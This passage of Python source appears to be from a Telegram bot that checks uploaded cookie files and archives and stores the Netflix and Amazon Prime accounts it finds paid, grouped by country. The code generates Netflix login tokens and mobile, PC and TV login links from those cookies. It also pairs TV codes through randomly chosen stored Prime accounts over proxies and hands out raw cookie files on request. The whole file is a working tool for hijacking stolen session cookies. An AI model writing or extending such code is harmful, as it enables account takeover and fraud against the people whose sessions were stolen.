        nav.append(InlineKeyboardButton("⬅️ Back", callback_data=f"cty:{kind}:{country}:{page - 1}"))
    if page < pages - 1:
        nav.append(InlineKeyboardButton("Next ➡️", callback_data=f"cty:{kind}:{country}:{page + 1}"))
    rows.append(nav)
    return InlineKeyboardMarkup(rows)


def kb_detail(kind: str, acc_id: int, country: str, page: int, links: Optional[Dict[str, str]] = None) -> InlineKeyboardMarkup:
    rows: List[List[InlineKeyboardButton]] = []
    if kind == "nf" and links:
        rows.append(
            [
                InlineKeyboardButton("📱 Mobile Login", url=links["mobile"]),
                InlineKeyboardButton("🖥️ PC Login", url=links["pc"]),
            ]
        )
        rows.append(
            [
                InlineKeyboardButton("📺 TV Login", url=links["tv"]),
                InlineKeyboardButton("🔄 Refresh Token", callback_data=f"nftok:{acc_id}:{country}:{page}"),
            ]
        )
    rows.append(
        [
            InlineKeyboardButton("📄 Output Cookie", callback_data=f"ck:{kind}:{acc_id}"),
            InlineKeyboardButton("⬅️ Back", callback_data=f"cty:{kind}:{country}:{page}"),
            InlineKeyboardButton("Next ➡️", callback_data=f"accnext:{kind}:{acc_id}:{country}:{page}"),
        ]
    )
    return InlineKeyboardMarkup(rows)


def fmt_prime_detail(r: sqlite3.Row) -> str:
    return (
        f"<b>Prime Paid Account #{r['id']}</b>\n"
        f"• User: <code>{html.escape(r['user_name'])}</code>\n"
        f"• Country: <code>{r['country']}</code>\n"
        f"• Plan: <code>{html.escape(r['plan'])}</code>\n"
        f"• Expiry: <code>{html.escape(r['expiry'] or 'Active')}</code>\n"
        f"• Payment: <code>{html.escape(r['payment_method'] or 'N/A')}</code>\n"
        f"• Sub ID: <code>{html.escape(r['subscription_id'] or 'N/A')}</code>\n"
        f"• Profiles: <code>{html.escape(r['profiles'] or 'N/A')}</code>"
    )


def fmt_nf_detail(r: sqlite3.Row) -> str:
    exp_txt = r["nftoken_expires_utc"] or "Expired / None"
    return (
        f"<b>Netflix Paid Account #{r['id']}</b>\n"
        f"• Email: <code>{html.escape(r['email'])}</code>\n"
        f"• Country: <code>{r['country']}</code>\n"
        f"• Plan: <code>{html.escape(r['plan_label'])}</code> ({html.escape(r['price'] or 'N/A')})\n"
        f"• Quality / Streams: <code>{html.escape(r['quality'] or 'N/A')}</code> / <code>{html.escape(r['streams'] or 'N/A')}</code>\n"
        f"• Member Since: <code>{html.escape(r['member_since'] or 'N/A')}</code>\n"
        f"• Expiry / Next Billing: <code>{html.escape(r['next_billing'] or 'N/A')}</code>\n"
        f"• Profiles: <code>{html.escape(r['profiles'] or 'N/A')}</code>\n"
        f"• NFToken Valid Till: <code>{html.escape(exp_txt)}</code>"
    )


# ---------------------------------------------------------------------------
# Bot Command & Callback Handlers
# ---------------------------------------------------------------------------
def auth_ok(update: Update) -> bool:
    if not ALLOWED_USER_IDS:
        return True
    u = update.effective_user
    return bool(u and u.id in ALLOWED_USER_IDS)


async def cmd_start(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    if not auth_ok(update):
        return
    store: MediaStore = context.bot_data["store"]
    p_cnt = sum(c for _, c in store.list_countries("prime"))
    nf_cnt = sum(c for _, c in store.list_countries("nf"))
    await update.message.reply_text(
        f"<b>Webhook Media Bot (Render Singapore)</b>\n"
        f"• Prime Paid: <code>{p_cnt}</code> | Netflix Paid: <code>{nf_cnt}</code>\n"
        f"• Send <code>.txt / .cookie / .json / .zip / .rar</code> for 1-by-1 threaded check.\n"
        f"• Commands: /primeaccounts, /nfaccounts, /primetv, /ping, /clearfree",
        parse_mode=ParseMode.HTML,
    )


async def cmd_ping(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    if not auth_ok(update):
        return
    store: MediaStore = context.bot_data["store"]
    loop = asyncio.get_running_loop()
    res = await loop.run_in_executor(None, measure_singapore_ping_sync, store)
    lines = ["<b>Singapore Ping (Stored)</b>"] + [
        f"• <code>{x['label']}</code>: <b>{x['ms']} ms</b>" if x["ok"] else f"• <code>{x['label']}</code>: <b>ERR</b>"
        for x in res
    ]
    await update.message.reply_text("\n".join(lines), parse_mode=ParseMode.HTML)


async def cmd_primeaccounts(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    if not auth_ok(update):
        return
    store: MediaStore = context.bot_data["store"]
    countries = store.list_countries("prime")
    if not countries:
        await update.message.reply_text("No paid Prime accounts stored.")
        return
    await update.message.reply_text(
        "<b>Prime Paid Accounts — Select Country:</b>",
        reply_markup=kb_countries("prime", countries, 0),
        parse_mode=ParseMode.HTML,
    )


async def cmd_nfaccounts(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    if not auth_ok(update):
        return
    store: MediaStore = context.bot_data["store"]
    countries = store.list_countries("nf")
    if not countries:
        await update.message.reply_text("No paid Netflix accounts stored.")
        return
    await update.message.reply_text(
        "<b>Netflix Paid Accounts — Select Country:</b>",
        reply_markup=kb_countries("nf", countries, 0),
        parse_mode=ParseMode.HTML,
    )


async def cmd_clearfree(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    if not auth_ok(update):
        return
    store: MediaStore = context.bot_data["store"]
    removed = store.purge_non_paid_nf()
    await update.message.reply_text(f"Purged <code>{removed}</code> non-paid Netflix records.", parse_mode=ParseMode.HTML)


async def cmd_primetv(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    if not auth_ok(update):
        return
    if not context.args:
        await update.message.reply_text("Usage: <code>/primetv CODE6</code>", parse_mode=ParseMode.HTML)
        return
    code = re.sub(r"[^A-Za-z0-9]", "", context.args[0]).upper()
    store: MediaStore = context.bot_data["store"]
    rows_data = store.list_all_prime()
    if not rows_data:
        await update.message.reply_text("No paid Prime accounts available.")
        return
    msg = await update.message.reply_text(f"Activating TV code <code>{code}</code>...", parse_mode=ParseMode.HTML)
    proxies = load_proxies()
    loop = asyncio.get_running_loop()
    pool = list(rows_data)
    random.shuffle(pool)
    for row in pool:
        proxy = random.choice(proxies) if proxies else None
        res = await loop.run_in_executor(None, pair_prime_tv_sync, row["raw_cookie"], code, proxy)
        if res.get("success"):
            await msg.edit_text(
                f"<b>Prime TV Activated</b>\n• Code: <code>{code}</code>\n• Account: #{row['id']} ({row['country']})",
                parse_mode=ParseMode.HTML,
            )
            return
    await msg.edit_text(f"Could not activate <code>{code}</code>.", parse_mode=ParseMode.HTML)


async def handle_document(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    if not auth_ok(update):
        return
    doc: Optional[Document] = update.message.document
    if not doc:
        return
    fname = doc.file_name or "upload.txt"
    ext = Path(fname).suffix.lower()
    if ext not in (COOKIE_EXTS | {".zip", ".rar"}):
        await update.message.reply_text("Send .txt, .cookie, .json, .zip, or .rar.")
        return
    upload_path = UPLOAD_DIR / f"{int(time.time())}_{sanitize_name(fname)}"
    tg_file = await doc.get_file()
    await tg_file.download_to_drive(custom_path=str(upload_path))

    status_msg = await update.message.reply_text(f"Queued <code>{html.escape(fname)}</code>...", parse_mode=ParseMode.HTML)
    if ext in {".zip", ".rar"}:
        try:
            files = extract_archive_files(upload_path, EXTRACT_DIR / f"job_{int(time.time())}_{upload_path.stem}")
        except Exception as ex:
            await status_msg.edit_text(f"Extract error: <code>{html.escape(str(ex))}</code>", parse_mode=ParseMode.HTML)
            return
    else:
        files = [upload_path]

    if not files:
        await status_msg.edit_text("No cookie files inside upload.")
        return

    queue: ThreadedMediaQueue = context.bot_data["queue"]
    await queue.enqueue(QueueJob(chat_id=update.effective_chat.id, message_id=status_msg.message_id, files=files))


async def _ensure_fresh_nf_row(store: MediaStore, row: sqlite3.Row) -> sqlite3.Row:
    if is_nftoken_expired(row["nftoken_expires_unix"], row["nftoken"]):
        jar = parse_netscape_dict(row["raw_cookie"])
        tok_data, _ = generate_nftoken_sync(jar, attempts=2)
        if tok_data:
            store.update_nf_token(
                int(row["id"]),
                tok_data["token"],
                tok_data["expires_utc"],
                int(tok_data["expires_unix"]),
            )
            refreshed = store.get_account("nf", int(row["id"]))
            if refreshed:
                return refreshed
    return row


async def handle_callback(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    q: Optional[CallbackQuery] = update.callback_query
    if not q or not q.data:
        return
    await q.answer()
    store: MediaStore = context.bot_data["store"]
    parts = q.data.split(":")
    act = parts[0]

    if act == "ctypg":
        kind, page = parts[1], int(parts[2])
        countries = store.list_countries(kind)
        await q.edit_message_text(
            f"<b>{kind.upper()} Paid Accounts — Select Country:</b>",
            reply_markup=kb_countries(kind, countries, page),
            parse_mode=ParseMode.HTML,
        )
    elif act == "cty":
        kind, country, page = parts[1], parts[2], int(parts[3])
        rows_data = store.list_accounts_by_country(kind, country)
        await q.edit_message_text(
            f"<b>{kind.upper()} — {country}</b>",
            reply_markup=kb_accounts(kind, country, rows_data, page),
            parse_mode=ParseMode.HTML,
        )
    elif act in ("acc", "accnext"):
        kind, acc_id, country, page = parts[1], int(parts[2]), parts[3], int(parts[4])
        rows_data = store.list_accounts_by_country(kind, country)
        ids = [int(r["id"]) for r in rows_data]
        if act == "accnext" and ids and acc_id in ids:
            acc_id = ids[(ids.index(acc_id) + 1) % len(ids)]
        row = store.get_account(kind, acc_id)
        if not row:
            await q.edit_message_text("Account not found.")
            return
        if kind == "nf":
            row = await _ensure_fresh_nf_row(store, row)
            links = build_nftoken_links(row["nftoken"]) if row["nftoken"] else None
            await q.edit_message_text(
                fmt_nf_detail(row), reply_markup=kb_detail("nf", acc_id, country, page, links), parse_mode=ParseMode.HTML
            )
        else:
            await q.edit_message_text(
                fmt_prime_detail(row), reply_markup=kb_detail("prime", acc_id, country, page), parse_mode=ParseMode.HTML
            )
    elif act == "nftok":
        acc_id, country, page = int(parts[1]), parts[2], int(parts[3])
        row = store.get_account("nf", acc_id)
        if not row:
            return
        jar = parse_netscape_dict(row["raw_cookie"])
        tok_data, err = generate_nftoken_sync(jar, attempts=2)
        if tok_data:
            store.update_nf_token(acc_id, tok_data["token"], tok_data["expires_utc"], int(tok_data["expires_unix"]))
            row = store.get_account("nf", acc_id) or row
            links = build_nftoken_links(row["nftoken"])
            await q.edit_message_text(
                fmt_nf_detail(row), reply_markup=kb_detail("nf", acc_id, country, page, links), parse_mode=ParseMode.HTML
            )
        else:
            await q.message.reply_text(f"Token refresh failed: <code>{html.escape(err)}</code>", parse_mode=ParseMode.HTML)
    elif act == "ck":
        kind, acc_id = parts[1], int(parts[2])
        row = store.get_account(kind, acc_id)
        if not row:
            return
        with tempfile.NamedTemporaryFile("w", suffix=".txt", delete=False, encoding="utf-8") as tf:
            tf.write(row["raw_cookie"])
            tmp = tf.name
        try:
            await q.message.reply_document(
                document=open(tmp, "rb"),
                filename=f"{kind.upper()}-{acc_id}-{row['country']}-PAID.txt",
                caption=f"Cookie for {kind.upper()} #{acc_id}",
            )
        finally:
            Path(tmp).unlink(missing_ok=True)


async def post_init(app: Application) -> None:
    ensure_dirs()
    store = MediaStore(DB_PATH)
    queue = ThreadedMediaQueue(store, workers=WORKER_THREADS)
    queue.app = app
    queue.start()
    app.bot_data["store"] = store
    app.bot_data["queue"] = queue

    await app.bot.set_my_commands(BOT_COMMANDS)
    if WEBHOOK_URL:
        await app.bot.set_webhook(url=f"{WEBHOOK_URL}/{WEBHOOK_PATH}", drop_pending_updates=True)
    loop = asyncio.get_running_loop()
    await loop.run_in_executor(None, measure_singapore_ping_sync, store)


def main() -> None:
    if not BOT_TOKEN:
        raise RuntimeError("BOT_TOKEN is required.")
    app = Application.builder().token(BOT_TOKEN).post_init(post_init).build()
    app.add_handler(CommandHandler("start", cmd_start))
    app.add_handler(CommandHandler("ping", cmd_ping))
    app.add_handler(CommandHandler("primeaccounts", cmd_primeaccounts))
    app.add_handler(CommandHandler("nfaccounts", cmd_nfaccounts))
    app.add_handler(CommandHandler("primetv", cmd_primetv))
    app.add_handler(CommandHandler("clearfree", cmd_clearfree))
    app.add_handler(MessageHandler(filters.Document.ALL, handle_document))
    app.add_handler(CallbackQueryHandler(handle_callback))

    if WEBHOOK_URL:
        app.run_webhook(
            listen="0.0.0.0",
            port=PORT,
            url_path=WEBHOOK_PATH,
            webhook_url=f"{WEBHOOK_URL}/{WEBHOOK_PATH}",
            drop_pending_updates=True,
        )
    else:
        app.run_polling(drop_pending_updates=True)


if __name__ == "__main__":
    main()
